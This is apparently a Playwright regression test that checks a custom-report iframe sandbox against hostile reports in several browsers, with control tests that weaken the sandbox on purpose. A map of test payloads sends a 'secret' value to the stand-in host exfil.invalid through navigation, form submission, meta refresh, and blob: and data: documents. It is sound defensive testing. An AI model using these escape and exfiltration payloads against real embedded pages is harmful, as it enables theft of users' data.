/**
 * Regression test for the custom-report sandbox (spec/045): the production host code
 * (`src/report-sdk/host`) mounts hostile reports in a page holding fake secrets, in real browsers.
 * jsdom enforces neither iframe sandboxing nor CSP, so unit tests can't check any of this.
 *
 * Two independent checks: each report says what it managed to do (posted to the harness), and every
 * request the browser makes is recorded here, so a leak is caught even if a report misreports.
 * The control tests weaken the sandbox on purpose and expect escapes, so a blind test can't pass.
 *
 * Run: npm run test:sandbox (Chromium, Firefox, WebKit) — CI runs Chromium.
 */
import { test as base, expect, type Page } from '@playwright/test';
import { readFileSync } from 'fs';
import { SECRETS } from './secrets';

const HARNESS = 'http://localhost:4473';
const ATTACK_SUITE = readFileSync(new URL('./reports/attack.html', import.meta.url), 'utf8');

type AttackResult = { name: string; blocked: boolean; detail: string };
type TestMessage = { __sandboxTest: string; [key: string]: unknown };
type HarnessWindow = Window & {
  __harness: {
    ready(): Promise<boolean>;
    mount(html: string): void;
    mountUnprotected(html: string): void;
    sendIssues(issues: unknown[]): void;
    messages(): TestMessage[];
  };
};

const carriesSecret = (text: string) => Object.values(SECRETS).some((secret) => text.includes(secret));

const test = base.extend<{ leaks: string[] }>({
  /**
   * Every request that isn't the harness loading itself. Requests from the report frame (or a worker
   * it started) count whatever their destination: a report needs no network at all. Leaked requests
   * get an empty 200, so nothing leaves the machine and, in control runs, the leak "succeeds".
   */
  leaks: async ({ context, page }, use) => {
    const leaks: string[] = [];
    await context.route('**/*', (route) => {
      const request = route.request();
      let fromHarness = false;
      try {
        fromHarness = request.frame() === page.mainFrame();
      } catch {
        // Worker and service-worker requests have no frame.
      }
      const url = request.url();
      if (fromHarness && url.startsWith(HARNESS) && !carriesSecret(url + (request.postData() ?? ''))) {
        return route.continue();
      }
      leaks.push(`${request.method()} ${url}${fromHarness ? '' : ' (not from the harness page)'}`);
      return route.fulfill({ status: 200, contentType: 'text/plain', body: '' });
    });
    // Not `routeWebSocket`: it patches the WebSocket constructor inside every frame, report included,
    // so it would record blocked attempts and change the page under test. This fires only for a
    // socket the browser really opens.
    page.on('websocket', (socket) => leaks.push(`WebSocket ${socket.url()}`));
    await use(leaks);
  },
});

async function openHarness(page: Page, { pageCsp = true } = {}) {
  await page.goto(`${HARNESS}/${pageCsp ? '' : '?pageCsp=0'}`);
  await page.waitForFunction(() => 'ready' in ((window as unknown as HarnessWindow).__harness ?? {}));
  // Rejects, failing the test, if the browser doesn't enforce the page policy.
  await page.evaluate(() => (window as unknown as HarnessWindow).__harness.ready());
}

const mount = (page: Page, html: string) =>
  page.evaluate((report) => (window as unknown as HarnessWindow).__harness.mount(report), html);

const mountUnprotected = (page: Page, html: string) =>
  page.evaluate((report) => (window as unknown as HarnessWindow).__harness.mountUnprotected(report), html);

const sendIssues = (page: Page, issues: unknown[]) =>
  page.evaluate((list) => (window as unknown as HarnessWindow).__harness.sendIssues(list), issues);

const messages = (page: Page, kind: string) =>
  page.evaluate(
    (wanted) => (window as unknown as HarnessWindow).__harness.messages().filter((m) => m.__sandboxTest === wanted),
    kind,
  );

/** Polls (not `waitForFunction`, which a report CSP would block) until the attack suite reports. */
async function attackResults(page: Page): Promise<AttackResult[]> {
  await expect.poll(async () => (await messages(page, 'attack-results')).length, { timeout: 30_000 }).toBe(1);
  const [message] = await messages(page, 'attack-results');
  return message.results as AttackResult[];
}

const notBlocked = (results: AttackResult[]) =>
  results.filter((result) => !result.blocked).map((result) => `${result.name}: ${result.detail}`);

// A report that tries to leave its frame. If it gets anywhere that runs script, that document posts
// `escaped` — with fresh globals, which is what makes a blob: document dangerous (WebRTC is back).
const ESCAPED_DOCUMENT = `<script>parent.postMessage({ __sandboxTest: 'escaped', rtc: typeof RTCPeerConnection }, '*')</script>`;
const navigatingReport = (navigate: string) =>
  `<script>
    parent.postMessage({ __sandboxTest: 'started' }, '*');
    const ESCAPED = ${JSON.stringify(ESCAPED_DOCUMENT).replace(/</g, '\\u003c')};
    setTimeout(() => { ${navigate} }, 50);
  </script>`;

const NAVIGATIONS: Record<string, string> = {
  'an https URL': `location.href = 'https://exfil.invalid/nav?d=secret';`,
  'a blob: document': `location.href = URL.createObjectURL(new Blob([ESCAPED], { type: 'text/html' }));`,
  'a data: document': `location.href = 'data:text/html,' + encodeURIComponent(ESCAPED);`,
  'a form submission': `
    const form = Object.assign(document.createElement('form'), { action: 'https://exfil.invalid/form', method: 'get' });
    form.append(Object.assign(document.createElement('input'), { name: 'd', value: 'secret' }));
    document.body.append(form);
    form.submit();`,
  'a meta refresh': `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv="refresh" content="0;url=https://exfil.invalid/refresh">');`,
};

/** Mounts a navigating report and waits long enough for any escape to have happened. */
async function attemptNavigation(page: Page, navigate: string) {
  await mount(page, navigatingReport(navigate));
  await expect.poll(async () => (await messages(page, 'started')).length).toBe(1);
  await page.waitForTimeout(1500);
}

test.describe('custom report sandbox', () => {
  test('delivers the issues to the report, and again when they change', async ({ page, leaks }) => {
    await openHarness(page);
    await mount(
      page,
      `<script>
        addEventListener('message', (event) => {
          if (event.source === parent && event.data?.type === 'issues') {
            parent.postMessage({ __sandboxTest: 'received', data: event.data }, '*');
          }
        });
      </script>`,
    );

    await sendIssues(page, [{ key: 'A-1' }]);
    await expect
      .poll(() => messages(page, 'received'))
      .toEqual([{ __sandboxTest: 'received', data: { type: 'issues', bridge: '1', issues: [{ key: 'A-1' }] } }]);

    await sendIssues(page, [{ key: 'A-2' }]);
    await expect
      .poll(async () => (await messages(page, 'received')).at(-1)?.data)
      .toEqual({
        type: 'issues',
        bridge: '1',
        issues: [{ key: 'A-2' }],
      });
    expect(leaks).toEqual([]);
  });

  test('blocks every attack in the suite', async ({ page, leaks }) => {
    await openHarness(page);
    await mount(page, ATTACK_SUITE);

    const results = await attackResults(page);

    expect(results.length).toBeGreaterThan(25);
    expect(notBlocked(results)).toEqual([]);
    expect(leaks).toEqual([]);
    expect(
      carriesSecret(
        JSON.stringify(await page.evaluate(() => (window as unknown as HarnessWindow).__harness.messages())),
      ),
    ).toBe(false);
  });

  for (const [target, navigate] of Object.entries(NAVIGATIONS)) {
    test(`stops a report navigating its frame to ${target}`, async ({ page, leaks }) => {
      await openHarness(page);

      await attemptNavigation(page, navigate);

      expect(await messages(page, 'escaped')).toEqual([]);
      expect(leaks).toEqual([]);
    });
  }
});

// The same attacks with protections removed: these must find escapes, or the tests above prove nothing.
test.describe('control: a weakened sandbox is caught', () => {
  test('an unprotected frame fails the attack suite and leaks requests', async ({ page, leaks }) => {
    await openHarness(page, { pageCsp: false });
    await mountUnprotected(page, ATTACK_SUITE);

    const escapes = notBlocked(await attackResults(page)).map((line) => line.split(':')[0]);

    expect(escapes).toEqual(
      expect.arrayContaining([
        'origin is opaque',
        'parent.localStorage (app token)',
        'WebRTC APIs removed',
        'fetch external',
      ]),
    );
    expect(leaks).toEqual(expect.arrayContaining([expect.stringContaining('https://exfil.invalid/')]));
  });

  test('without the page policy, a report escapes to a blob: document with WebRTC back', async ({ page }) => {
    await openHarness(page, { pageCsp: false });

    await attemptNavigation(page, NAVIGATIONS['a blob: document']);

    expect(await messages(page, 'escaped')).toEqual([{ __sandboxTest: 'escaped', rtc: 'function' }]);
  });
});
